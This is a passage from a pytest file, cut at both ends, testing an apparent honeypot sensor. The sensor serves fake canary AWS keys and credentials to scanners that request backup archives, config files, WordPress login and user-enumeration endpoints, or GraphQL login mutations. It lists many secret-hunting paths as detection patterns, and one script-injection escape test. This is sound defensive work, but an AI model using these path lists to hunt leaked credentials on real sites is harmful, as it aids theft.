    access_key = FAKE_TRACEBIT["aws"]["awsAccessKeyId"]
    assert j["data"]["currentUser"]["apiToken"] == access_key
    assert j["data"]["currentUser"]["awsAccessKeyId"] == access_key
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "graphql-credential-canary"
    assert entries[-1]["canaryStatus"] == "issued"
    assert "aws" in entries[-1]["canaryTypes"]


async def test_dispatch_graphql_auth_mutation_captures_username(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    payload = json.dumps({
        "query": "mutation { login(username: \"victim@example.com\", password: \"hunter2\") { token user { id } } }",
    })
    resp = await flux_client.post(
        "/api/gql",
        data=payload,
        headers={"Content-Type": "application/json", "X-Forwarded-For": "203.0.113.94"},
    )
    assert resp.status == 200
    body = await resp.read()
    j = json.loads(body)
    assert j["data"]["login"]["token"] == FAKE_TRACEBIT["aws"]["awsAccessKeyId"]
    entries = _log_entries(flux_client.log_path)
    last = entries[-1]
    assert last["result"] == "graphql-auth-canary"
    assert last["graphqlUsername"] == "victim@example.com"
    assert last["graphqlHasPassword"] is True
    assert "hunter2" not in json.dumps(last), "password value must not be logged"


async def test_dispatch_graphql_auth_mutation_no_api_key_returns_error(
    flux_client, monkeypatch,
):
    """Without TRACEBIT_API_KEY we still log the username + has-password
    but return an `Invalid credentials` envelope rather than a stale
    canary. No `data` key in the response — pure errors envelope."""
    monkeypatch.setattr(tbenv, "API_KEY", "")
    payload = json.dumps({
        "query": "mutation { login(username: \"user2@example.com\", password: \"x\") { token } }",
    })
    resp = await flux_client.post(
        "/graphql/api",
        data=payload,
        headers={"Content-Type": "application/json", "X-Forwarded-For": "203.0.113.95"},
    )
    assert resp.status == 200
    j = json.loads(await resp.read())
    assert "errors" in j
    assert "data" not in j
    entries = _log_entries(flux_client.log_path)
    last = entries[-1]
    assert last["result"] == "graphql-auth-error"
    assert last["graphqlUsername"] == "user2@example.com"
    assert last["graphqlHasPassword"] is True


async def test_dispatch_graphql_empty_body_returns_syntax_error(flux_client):
    resp = await flux_client.post(
        "/graphql",
        data=b"",
        headers={"Content-Type": "application/json", "X-Forwarded-For": "203.0.113.96"},
    )
    assert resp.status == 200
    j = json.loads(await resp.read())
    assert "errors" in j
    assert "data" not in j
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "graphql-syntax-error"


async def test_dispatch_graphql_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "GRAPHQL_ENABLED", False)
    resp = await flux_client.post(
        "/graphql",
        data=b'{"query":"{__schema{types{name}}}"}',
        headers={"Content-Type": "application/json", "X-Forwarded-For": "203.0.113.97"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- Backup-archive canary trap ---


def test_backup_archive_enabled_by_default():
    assert tbenv.BACKUP_ARCHIVE_ENABLED


@pytest.mark.parametrize("path,ext", [
    # Standard dictionary base names.
    ("/backup.zip", "zip"),
    ("/backup.tar.gz", "tar.gz"),
    ("/database.zip", "zip"),
    ("/db.sql.gz", "sql.gz"),
    ("/www.tar.gz", "tar.gz"),
    ("/site.tar.gz", "tar.gz"),
    ("/wordpress.zip", "zip"),
    ("/wp-content.tar.gz", "tar.gz"),
    ("/public_html.tar.gz", "tar.gz"),
    ("/htdocs.zip", "zip"),
    ("/.env.zip", "zip"),
    ("/secrets.tar.gz", "tar.gz"),
    ("/full_backup.tar.bz2", "tar.bz2"),
    ("/archive.7z", "7z"),
    ("/backup.rar", "rar"),
    ("/db.tar.xz", "tar.xz"),
    ("/code.tgz", "tgz"),
    # IP-octet / numeric synthesis shapes — the novel scanner-side
    # filename generation observed in May 2026.
    ("/65.20.84.180.tar.gz", "tar.gz"),
    ("/84.180.tar.gz", "tar.gz"),
    ("/84.tar.gz", "tar.gz"),
    ("/65.20.84.180.zip", "zip"),
    ("/84.180.sql.gz", "sql.gz"),
    # Year / yearmonth / yearmonthday synthesis shapes.
    ("/2026.tar.gz", "tar.gz"),
    ("/2025.zip", "zip"),
    ("/202603.tar.gz", "tar.gz"),
    ("/20260310.zip", "zip"),
    # Separated date spellings — the numeric-only form was missing these
    # while the same dictionary pass walked both.
    ("/2026-09.zip", "zip"),
    ("/2026-10.sql", "sql"),
    ("/2026_10_09.tar.gz", "tar.gz"),
    # Month names, bare and with a year on either side. A hand-rotated
    # backup is named after the month, not the epoch.
    ("/apr.zip", "zip"),
    ("/april.sql", "sql"),
    ("/april-2026.zip", "zip"),
    ("/2026-april.zip", "zip"),
    ("/sept.tar.gz", "tar.gz"),
    # Compound stems: a base name glued to a backup word, in either
    # order and with any separator, optionally carrying a date.
    ("/database-backup.zip", "zip"),
    ("/db_dump.sql", "sql"),
    ("/backupdb.zip", "zip"),
    ("/dbdump.sql", "sql"),
    ("/backup-april-2026.zip", "zip"),
    ("/backup-2026-09.zip", "zip"),
    ("/backup-202610.zip", "zip"),
    ("/config_backup.zip", "zip"),
    # Uncompressed dump spellings walked in the same column as `.sql`.
    ("/backup.dump", "dump"),
    ("/db.dmp", "dmp"),
    ("/database.pgsql", "pgsql"),
    ("/dump.psql", "psql"),
    ("/dump.rdb", "rdb"),
    # One directory segment, when that segment is itself a base name:
    # the same cross product asked for one level down.
    ("/sql/db.sql", "sql"),
    ("/backup/dump.sql", "sql"),
    ("/backups/db.sql", "sql"),
    ("/admin/backup.sql", "sql"),
    ("/wp-content/mysql.sql", "sql"),
    ("/backup/backup.tar.gz", "tar.gz"),
    # Engine / webroot / generic leaf names walked beside `backup`.
    ("/mysql.sql", "sql"),
    ("/postgres.sql", "sql"),
    ("/schema.sql", "sql"),
    ("/wwwroot.zip", "zip"),
    ("/webroot.tar.gz", "tar.gz"),
    ("/latest.zip", "zip"),
    ("/credentials.zip", "zip"),
])
def test_is_backup_archive_path_matches(path, ext):
    assert tbenv.is_backup_archive_path(path), f"expected match: {path}"
    assert tbenv._backup_archive_match(path) == ext


@pytest.mark.parametrize("path", [
    # Non-archive extensions.
    "/backup.php",
    "/backup.html",
    "/backup",
    "/database",
    # Unknown base names without IP / date shape.
    "/randomgarbage.tar.gz",
    "/x.zip",
    "/qzzzzzzzzz.7z",
    # Empty / weird shapes.
    "/.tar.gz",
    "/",
    "//backup.zip",  # double-slash isn't accepted by the regex
    "/backup//db.sql",  # same, with the empty segment in the middle
    # More than one directory segment, or a directory a backup would not
    # be written to. The one allowed segment has to be a base name.
    "/a/b/c.zip",
    "/wp-content/uploads/backup.zip",
    "/vendor/backup.zip",
    "/assets/backup.zip",
    # `.bak` belongs to the app-config leftover family, which answers it
    # with the named file's own renderer. Claiming it here would replace
    # a correct answer with a tarball.
    "/config.php.bak",
    "/web.config.bak",
    # `.db` / `.sqlite` belong to the embedded-database trap, which
    # serves a real database rather than an archive.
    "/database.sqlite",
    "/app.db",
    # A compound needs at least one backup word — two bare base names
    # glued together is not a backup filename.
    "/www-site.zip",
    # A month-shaped stem that is not a month.
    "/aprz.zip",
    "/banana.zip",
])
def test_is_backup_archive_path_non_match(path):
    assert not tbenv.is_backup_archive_path(path), f"unexpected match: {path}"


def test_is_backup_archive_path_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "BACKUP_ARCHIVE_ENABLED", False)
    assert not tbenv.is_backup_archive_path("/backup.tar.gz")


@pytest.mark.parametrize("path", [
    "/example.net.zip",
    "/example.net.tar.gz",
    "/example.zip",
    "/example.7z",
])
def test_host_derived_stem_matches_only_the_requested_host(path):
    """The domain-shaped sibling of the IP synthesis: a scanner builds
    the filename from the target's identity. Scoped to the host on the
    request, so it cannot turn into a wildcard on dotted stems."""
    assert tbenv.is_backup_archive_path(path, "example.net"), path
    assert tbenv.is_backup_archive_path(path, "example.net:8443"), path
    # Another host's name is not a backup filename here.
    assert not tbenv.is_backup_archive_path(path, "unrelated.test"), path
    # And without a host there is nothing to compare against.
    assert not tbenv.is_backup_archive_path(path), path


def test_build_backup_archive_body_zip_is_valid_zip():
    body, ct = tbenv._build_backup_archive_body(FAKE_TRACEBIT, "zip")
    assert ct == "application/zip"
    import io as _io, zipfile as _zf
    with _zf.ZipFile(_io.BytesIO(body)) as z:
        names = z.namelist()
        assert ".env" in names
        assert "backup.sql" in names
        env_content = z.read(".env")
        assert b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in env_content
        assert b"AWS_SECRET_ACCESS_KEY=" in env_content


def test_build_backup_archive_body_tar_gz_is_valid_tar_gz():
    body, ct = tbenv._build_backup_archive_body(FAKE_TRACEBIT, "tar.gz")
    assert ct == "application/gzip"
    import io as _io, tarfile as _tf
    with _tf.open(fileobj=_io.BytesIO(body), mode="r:gz") as t:
        names = t.getnames()
        assert ".env" in names
        assert "backup.sql" in names
        env_member = t.extractfile(".env")
        assert env_member is not None
        env_content = env_member.read()
        assert b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in env_content


def test_build_backup_archive_body_sql_gz_is_gzipped_sql():
    body, ct = tbenv._build_backup_archive_body(FAKE_TRACEBIT, "sql.gz")
    assert ct == "application/gzip"
    import gzip as _gz
    plain = _gz.decompress(body)
    assert b"-- MySQL dump" in plain
    assert b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in plain


@pytest.mark.parametrize("ext_family", [
    "tar.gz", "tar.bz2", "tar.xz", "tar", "tgz",
    "sql.gz", "sql.bz2", "sql", "gz", "bz2", "xz",
    "zip", "7z", "rar", "zst",
])
def test_build_backup_archive_body_embeds_canary(ext_family):
    """Across every supported extension family, the rendered body must
    contain the canary AWS access key id when decoded with the
    appropriate codec. Harvesters that grep raw bytes still find it
    for `.7z` / `.rar` / `.zst` (we serve tar.gz under the claimed
    Content-Type for those)."""
    body, ct = tbenv._build_backup_archive_body(FAKE_TRACEBIT, ext_family)
    assert isinstance(body, bytes) and len(body) > 0
    # Decode if we can; otherwise grep raw bytes.
    if ext_family == "zip":
        import io as _io, zipfile as _zf
        with _zf.ZipFile(_io.BytesIO(body)) as z:
            assert b"AKIAFAKEEXAMPLE01" in z.read(".env")
    elif ext_family in ("tar.gz", "tgz", "7z", "rar", "zst"):
        import io as _io, tarfile as _tf
        with _tf.open(fileobj=_io.BytesIO(body), mode="r:gz") as t:
            env_m = t.extractfile(".env")
            assert env_m is not None
            assert b"AKIAFAKEEXAMPLE01" in env_m.read()
    elif ext_family in ("tar.bz2", "tbz2"):
        import io as _io, tarfile as _tf
        with _tf.open(fileobj=_io.BytesIO(body), mode="r:bz2") as t:
            assert b"AKIAFAKEEXAMPLE01" in t.extractfile(".env").read()
    elif ext_family in ("tar.xz", "txz"):
        import io as _io, tarfile as _tf
        with _tf.open(fileobj=_io.BytesIO(body), mode="r:xz") as t:
            assert b"AKIAFAKEEXAMPLE01" in t.extractfile(".env").read()
    elif ext_family == "tar":
        import io as _io, tarfile as _tf
        with _tf.open(fileobj=_io.BytesIO(body), mode="r:") as t:
            assert b"AKIAFAKEEXAMPLE01" in t.extractfile(".env").read()
    elif ext_family == "sql.gz":
        import gzip as _gz
        assert b"AKIAFAKEEXAMPLE01" in _gz.decompress(body)
    elif ext_family == "sql.bz2":
        import bz2 as _bz2
        assert b"AKIAFAKEEXAMPLE01" in _bz2.decompress(body)
    elif ext_family == "sql":
        assert b"AKIAFAKEEXAMPLE01" in body
    elif ext_family == "gz":
        import gzip as _gz
        assert b"AKIAFAKEEXAMPLE01" in _gz.decompress(body)
    elif ext_family == "bz2":
        import bz2 as _bz2
        assert b"AKIAFAKEEXAMPLE01" in _bz2.decompress(body)
    elif ext_family == "xz":
        import lzma as _lzma
        assert b"AKIAFAKEEXAMPLE01" in _lzma.decompress(body)


def test_build_backup_archive_body_per_hit_db_password_is_unique():
    """The fake DB password embedded in the .sql / .env body must
    differ between renders so the archive isn't a fleet-wide
    fingerprint."""
    body_a, _ = tbenv._build_backup_archive_body(FAKE_TRACEBIT, "zip")
    body_b, _ = tbenv._build_backup_archive_body(FAKE_TRACEBIT, "zip")
    assert body_a != body_b, "two backup-archive renders identical — DB password not random"


@pytest.mark.parametrize("path,ext_family,expected_ct", [
    ("/backup.zip", "zip", "application/zip"),
    ("/database.tar.gz", "tar.gz", "application/gzip"),
    ("/db.sql.gz", "sql.gz", "application/gzip"),
    ("/full_backup.tar.bz2", "tar.bz2", "application/x-bzip2"),
    ("/archive.7z", "7z", "application/x-7z-compressed"),
    ("/65.20.84.180.tar.gz", "tar.gz", "application/gzip"),
    ("/2026.zip", "zip", "application/zip"),
])
async def test_dispatch_routes_backup_archive_to_trap(
    flux_client, monkeypatch, path, ext_family, expected_ct,
):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "BACKUP_ARCHIVE_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.50"})
    assert resp.status == 200
    assert resp.headers["Content-Type"] == expected_ct
    assert resp.headers["Cache-Control"] == "no-store"
    assert "Content-Disposition" in resp.headers
    body = await resp.read()
    assert len(body) > 0
    # AKIA literal should be reachable somewhere in the bytes for
    # archive formats we can actually decode without going via the
    # codec (raw .sql, .zip central-dir comment, tar header bytes
    # — for compressed formats it's encoded so we don't grep raw).
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "backup-archive"
    assert entries[-1]["archiveExt"] == ext_family


async def test_dispatch_backup_archive_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "BACKUP_ARCHIVE_ENABLED", False)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get("/backup.tar.gz", headers={"X-Forwarded-For": "203.0.113.51"})
    assert resp.status == 404


async def test_dispatch_backup_archive_without_api_key_returns_404(flux_client, monkeypatch):
    """No TRACEBIT_API_KEY → the trap stays silent (consistent with
    `/.env` / fake-git behaviour)."""
    monkeypatch.setattr(tbenv, "API_KEY", "")
    monkeypatch.setattr(tbenv, "BACKUP_ARCHIVE_ENABLED", True)
    resp = await flux_client.get("/backup.tar.gz", headers={"X-Forwarded-For": "203.0.113.52"})
    assert resp.status == 404


async def test_dispatch_backup_archive_does_not_shadow_exact_canary_paths(
    flux_client, monkeypatch,
):
    """`/backup.sql` is the existing sql-dump CanaryTrap exact-path
    entry; the backup-archive pattern matcher must run AFTER the
    canary-trap lookup so that path still routes to sql-dump (not
    the pattern handler's `sql` family)."""
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "BACKUP_ARCHIVE_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get("/backup.sql", headers={"X-Forwarded-For": "203.0.113.53"})
    assert resp.status == 200
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "sql-dump"  # not "backup-archive"


# --- Heroku / .NET / IIS / Composer / Dockerfile canary traps ---


@pytest.mark.parametrize("path,needle", [
    ("/procfile", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/heroku.yml", b"AWS_ACCESS_KEY_ID: AKIAFAKEEXAMPLE01"),
    ("/heroku.yaml", b"AWS_ACCESS_KEY_ID: AKIAFAKEEXAMPLE01"),
    ("/app.json", b'"value": "AKIAFAKEEXAMPLE01"'),
    ("/appsettings.json", b'"AccessKey": "AKIAFAKEEXAMPLE01"'),
    ("/appsettings.production.json", b'"AccessKey": "AKIAFAKEEXAMPLE01"'),
    ("/appsettings.development.json", b'"AccessKey": "AKIAFAKEEXAMPLE01"'),
    ("/appsettings.staging.json", b'"AccessKey": "AKIAFAKEEXAMPLE01"'),
    ("/web.config", b'value="AKIAFAKEEXAMPLE01"'),
    ("/web.config.bak", b'value="AKIAFAKEEXAMPLE01"'),
    ("/auth.json", b'"username": "deploybot42"'),
    ("/auth.json", b'"password": "p@ssCanaryValue"'),
    ("/dockerfile", b"ARG AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/dockerfile.prod", b"ARG AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/containerfile", b"ARG AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
])
def test_heroku_tier_renderers_embed_canary(path, needle):
    trap = tbenv._TRAP_BY_PATH[path]
    body = trap.render(FAKE_TRACEBIT)
    assert needle in body, f"expected {needle!r} in rendered {path}; got {body[:300]!r}"


@pytest.mark.parametrize("path", [
    "/appsettings.json",
    "/web.config",
])
def test_heroku_tier_renderers_emit_per_hit_db_password(path):
    """The DB password / machine key in these renderers must vary per
    render so two sensors don't ship the same bytes."""
    trap = tbenv._TRAP_BY_PATH[path]
    body_1 = trap.render(FAKE_TRACEBIT)
    body_2 = trap.render(FAKE_TRACEBIT)
    assert body_1 != body_2, f"{path} renders identically — DB password / key not randomized"


@pytest.mark.parametrize("path,expected_result", [
    ("/Procfile", "procfile"),
    ("/heroku.yml", "heroku-yml"),
    ("/app.json", "heroku-app-json"),
    ("/appsettings.json", "appsettings-json"),
    ("/AppSettings.json", "appsettings-json"),  # case-insensitive
    ("/Web.config", "iis-web-config"),
    ("/auth.json", "composer-auth-json"),
    ("/Dockerfile", "dockerfile"),
    ("/Dockerfile.prod", "dockerfile"),
])
async def test_dispatch_routes_heroku_tier_paths_to_trap(
    flux_client, monkeypatch, path, expected_result,
):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.60"})
    assert resp.status == 200
    body = await resp.read()
    assert b"AKIAFAKEEXAMPLE01" in body or b"deploybot42" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == expected_result


# --- WordPress wp-login canary ---


def test_wp_login_enabled_by_default():
    assert tbenv.WP_LOGIN_ENABLED


@pytest.mark.parametrize("path", [
    "/wp-login.php",
    "/wp-login.PHP",
])
def test_wp_login_path_match(path):
    assert tbenv.is_wp_login_path(path)


@pytest.mark.parametrize("path", [
    "/wp-login.php.bak", "/login", "/wp-login", "/.env",
])
def test_wp_login_path_no_match(path):
    assert not tbenv.is_wp_login_path(path)


@pytest.mark.parametrize("path", [
    "/wp-admin/",
    "/wp-admin/index.php",
    "/wp-admin/admin.php",
    "/wp-admin/profile.php",
    "/wp-admin/admin-ajax.php",
    "/wp-admin/install.php",
])
def test_wp_admin_path_match(path):
    assert tbenv.is_wp_admin_path(path)


@pytest.mark.parametrize("path", [
    "/wp-admin", "/wp-admin/css/colors.css", "/login",
])
def test_wp_admin_path_no_match(path):
    assert not tbenv.is_wp_admin_path(path)


def test_wp_login_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "WP_LOGIN_ENABLED", False)
    assert not tbenv.is_wp_login_path("/wp-login.php")
    assert not tbenv.is_wp_admin_path("/wp-admin/index.php")


def test_wp_login_render_html_includes_nonce_and_form_fields():
    body = tbenv.render_wp_login_html(nonce="abc123", redirect_to="/wp-admin/")
    assert b'name="_wpnonce"' in body
    assert b'value="abc123"' in body
    assert b'name="log"' in body
    assert b'name="pwd"' in body
    assert b'name="testcookie"' in body
    assert b'name="wp-submit"' in body
    assert b'action="/wp-login.php"' in body
    assert b'name="redirect_to"' in body


def test_wp_login_render_escapes_nonce():
    body = tbenv.render_wp_login_html(nonce='"><script>x', redirect_to="/wp-admin/")
    assert b"<script>" not in body
    assert b"&quot;" in body


def test_wp_login_nonce_store_and_check():
    tbenv._WP_LOGIN_NONCE_CACHE.clear()
    tbenv._wp_login_nonce_store("10.0.0.1", "nonce1")
    assert tbenv._wp_login_nonce_check("10.0.0.1", "nonce1")
    assert not tbenv._wp_login_nonce_check("10.0.0.1", "wrong")
    assert not tbenv._wp_login_nonce_check("10.0.0.2", "nonce1")
    tbenv._WP_LOGIN_NONCE_CACHE.clear()


def test_wp_login_extract_creds():
    body = b"log=admin&pwd=hunter2&_wpnonce=abc123&testcookie=1&redirect_to=/wp-admin/&wp-submit=Log+In"
    result = tbenv.extract_wp_login_creds(body, "application/x-www-form-urlencoded")
    assert result["log"] == "admin"
    assert result["hasPwd"] == "true"
    assert result["_wpnonce"] == "abc123"
    assert result["testcookie"] == "1"
    assert result["redirect_to"] == "/wp-admin/"
    assert "pwd" not in result


async def test_dispatch_get_wp_login_returns_login_page(flux_client, monkeypatch):
    resp = await flux_client.get(
        "/wp-login.php", headers={"X-Forwarded-For": "203.0.113.70"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("text/html")
    body = await resp.read()
    assert b'name="log"' in body
    assert b'name="_wpnonce"' in body
    entries = _log_entries(flux_client.log_path)
    assert len(entries) == 1
    assert entries[0]["result"] == "wp-login-probe"
    assert entries[0]["status"] == 200
    assert "wpLoginNonceIssued" in entries[0]


async def test_dispatch_post_wp_login_captures_credentials(flux_client, monkeypatch):
    resp = await flux_client.get(
        "/wp-login.php", headers={"X-Forwarded-For": "203.0.113.71"},
    )
    assert resp.status == 200
    entries = _log_entries(flux_client.log_path)
    nonce = entries[-1]["wpLoginNonceIssued"]

    resp = await flux_client.post(
        "/wp-login.php",
        data=f"log=admin&pwd=secret&_wpnonce={nonce}&testcookie=1",
        headers={
            "X-Forwarded-For": "203.0.113.71",
            "Content-Type": "application/x-www-form-urlencoded",
            "Cookie": "wordpress_test_cookie=WP+Cookie+check",
        },
        allow_redirects=False,
    )
    assert resp.status == 302
    assert resp.headers["Location"] == "/wp-login.php?reauth=1"
    entries = _log_entries(flux_client.log_path)
    post_entry = entries[-1]
    assert post_entry["result"] == "wp-login-credentials"
    assert post_entry["wpLoginUsername"] == "admin"
    assert post_entry["wpLoginHasPwd"] is True
    assert post_entry["wpLoginNonceMatch"] is True
    assert post_entry["wpLoginTestcookiePresent"] is True


async def test_dispatch_post_wp_login_without_nonce_echo(flux_client, monkeypatch):
    resp = await flux_client.post(
        "/wp-login.php",
        data="log=bob&pwd=pass123",
        headers={
            "X-Forwarded-For": "203.0.113.72",
            "Content-Type": "application/x-www-form-urlencoded",
        },
        allow_redirects=False,
    )
    assert resp.status == 302
    entries = _log_entries(flux_client.log_path)
    post_entry = entries[-1]
    assert post_entry["result"] == "wp-login-credentials"
    assert post_entry["wpLoginUsername"] == "bob"
    assert post_entry["wpLoginNonceMatch"] is False
    assert post_entry["wpLoginTestcookiePresent"] is False


async def test_dispatch_get_wp_admin_redirects_to_login(flux_client, monkeypatch):
    resp = await flux_client.get(
        "/wp-admin/index.php",
        headers={"X-Forwarded-For": "203.0.113.73"},
        allow_redirects=False,
    )
    assert resp.status == 302
    assert "/wp-login.php?" in resp.headers["Location"]
    assert "redirect_to=" in resp.headers["Location"]
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "wp-admin-redirect"


async def test_dispatch_wp_login_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "WP_LOGIN_ENABLED", False)
    resp = await flux_client.get(
        "/wp-login.php", headers={"X-Forwarded-For": "203.0.113.74"},
    )
    assert resp.status == 404


# --- WordPress user-enumeration trap ---


def test_wp_user_enum_enabled_by_default():
    assert tbenv.WP_USER_ENUM_ENABLED


@pytest.mark.parametrize("path", [
    "/wp-json/wp/v2/users",
    "/wp-json/wp/v2/users/",
    "/wp-json/wp/v2/users?per_page=100",
    "/wp-json/wp/v2/users?context=embed",
    "/wp-json/wp/v2/users/1",
    "/wp-json/wp/v2/users/2",
    "/wp-json/wp/v2/users/3",
    "/wp-json/WP/v2/Users",
    "/wp-sitemap-users-1.xml",
    "/wp-sitemap-users-2.xml",
    "/wp-sitemap-users-12.xml",
    "/author-sitemap.xml",
    "/author-sitemap1.xml",
    "/author-sitemap2.xml",
])
def test_wp_user_enum_path_match(path):
    assert tbenv.is_wp_user_enum_path(path)


@pytest.mark.parametrize("path", [
    # Adjacent WP REST namespaces but NOT the user list.
    "/wp-json/wp/v2/users/me",
    "/wp-json/wp/v2/users/me/",
    "/wp-json/wp/v2/posts",
    "/wp-json/gravitysmtp/v1/config",
    # Sitemaps that aren't user shards.
    "/wp-sitemap.xml",
    "/wp-sitemap-posts-post-1.xml",
    "/sitemap.xml",
    # Generic noise.
    "/wp-login.php",
    "/.env",
    "/",
])
def test_wp_user_enum_path_no_match(path):
    assert not tbenv.is_wp_user_enum_path(path)


def test_wp_user_enum_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "WP_USER_ENUM_ENABLED", False)
    assert not tbenv.is_wp_user_enum_path("/wp-json/wp/v2/users")
    assert not tbenv.is_wp_user_enum_path("/wp-sitemap-users-1.xml")
    assert not tbenv.is_wp_user_enum_path("/author-sitemap.xml")


def test_wp_user_enum_rest_list_returns_full_user_array():
    body = tbenv.render_wp_user_enum_rest_list("example.com")
    parsed = json.loads(body.decode("utf-8"))
    assert isinstance(parsed, list)
    assert len(parsed) == len(tbenv._WP_USER_ENUM_FAKE_USERS)
    # First user must look admin-shaped at id 1 (matches stock WP).
    assert parsed[0]["id"] == 1
    assert parsed[0]["slug"] == "admin"
    assert parsed[0]["link"] == "https://example.com/author/admin/"
    assert "avatar_urls" in parsed[0]
    for slot, rendered in zip(tbenv._WP_USER_ENUM_FAKE_USERS, parsed):
        assert rendered["slug"] == slot["slug"]


def test_wp_user_enum_rest_single_known_id_returns_user():
    body = tbenv.render_wp_user_enum_rest_single("example.com", 1)
    parsed = json.loads(body.decode("utf-8"))
    assert parsed["id"] == 1
    assert parsed["slug"] == "admin"
    assert "avatar_urls" in parsed


def test_wp_user_enum_rest_single_unknown_id_returns_wp_error_envelope():
    body = tbenv.render_wp_user_enum_rest_single("example.com", 999)
    parsed = json.loads(body.decode("utf-8"))
    # Mirrors stock WordPress's not-found envelope shape.
    assert parsed["code"] == "rest_user_invalid_id"
    assert parsed["data"]["status"] == 404


def test_wp_user_enum_sitemap_xml_lists_each_fake_author():
    body = tbenv.render_wp_user_enum_sitemap_xml("example.com")
    assert body.startswith(b"<?xml")
    assert b"<urlset" in body
    for slot in tbenv._WP_USER_ENUM_FAKE_USERS:
        assert f"/author/{slot['slug']}/".encode("utf-8") in body


def test_wp_user_enum_yoast_xml_lists_each_fake_author():
    body = tbenv.render_wp_user_enum_yoast_xml("example.com")
    assert body.startswith(b"<?xml")
    for slot in tbenv._WP_USER_ENUM_FAKE_USERS:
        assert f"/author/{slot['slug']}/".encode("utf-8") in body
    # Yoast's lastmod marker is part of its sitemap shape.
    assert b"<lastmod>" in body


@pytest.mark.parametrize("bad_host", [
    "", "host with space", "host\nwith\nnewline", "host\"injected",
])
def test_wp_user_enum_host_falls_back_for_bad_host(bad_host):
    """Invalid Host header must not corrupt JSON / XML output."""
    body = tbenv.render_wp_user_enum_rest_list(bad_host)
    parsed = json.loads(body.decode("utf-8"))
    assert parsed[0]["link"].startswith("https://example.com/")


async def test_dispatch_routes_wp_user_enum_rest_list_to_json(flux_client):
    resp = await flux_client.get(
        "/wp-json/wp/v2/users",
        headers={"X-Forwarded-For": "203.0.113.75", "Host": "example.com"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("application/json")
    body = await resp.read()
    parsed = json.loads(body.decode("utf-8"))
    assert isinstance(parsed, list) and parsed[0]["slug"] == "admin"
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "wp-user-enum-rest-list"
    assert entries[-1]["wpUserEnumVariant"] == "rest-list"


async def test_dispatch_routes_wp_user_enum_rest_single_unknown_id_404s(flux_client):
    resp = await flux_client.get(
        "/wp-json/wp/v2/users/999",
        headers={"X-Forwarded-For": "203.0.113.76", "Host": "example.com"},
    )
    assert resp.status == 404
    body = await resp.read()
    parsed = json.loads(body.decode("utf-8"))
    assert parsed["code"] == "rest_user_invalid_id"
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "wp-user-enum-rest-single"


async def test_dispatch_routes_wp_user_enum_core_sitemap_to_xml(flux_client):
    resp = await flux_client.get(
        "/wp-sitemap-users-1.xml",
        headers={"X-Forwarded-For": "203.0.113.77", "Host": "example.com"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("application/xml")
    body = await resp.read()
    assert b"<urlset" in body and b"/author/admin/" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "wp-user-enum-core-sitemap"


async def test_dispatch_routes_wp_user_enum_yoast_sitemap_to_xml(flux_client):
    resp = await flux_client.get(
        "/author-sitemap.xml",
        headers={"X-Forwarded-For": "203.0.113.78", "Host": "example.com"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"<lastmod>" in body and b"/author/admin/" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "wp-user-enum-yoast-sitemap"


async def test_dispatch_wp_user_enum_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "WP_USER_ENUM_ENABLED", False)
    resp = await flux_client.get(
        "/wp-json/wp/v2/users",
        headers={"X-Forwarded-For": "203.0.113.79", "Host": "example.com"},
    )
    assert resp.status == 404


# --- WordPress XML-RPC trap (/xmlrpc.php) ---


def test_wp_xmlrpc_enabled_by_default():
    assert tbenv.WP_XMLRPC_ENABLED


@pytest.mark.parametrize("path", ["/xmlrpc.php", "/XMLRPC.PHP"])
def test_wp_xmlrpc_path_match(path):
    assert tbenv.is_wp_xmlrpc_path(path)


@pytest.mark.parametrize("path", [
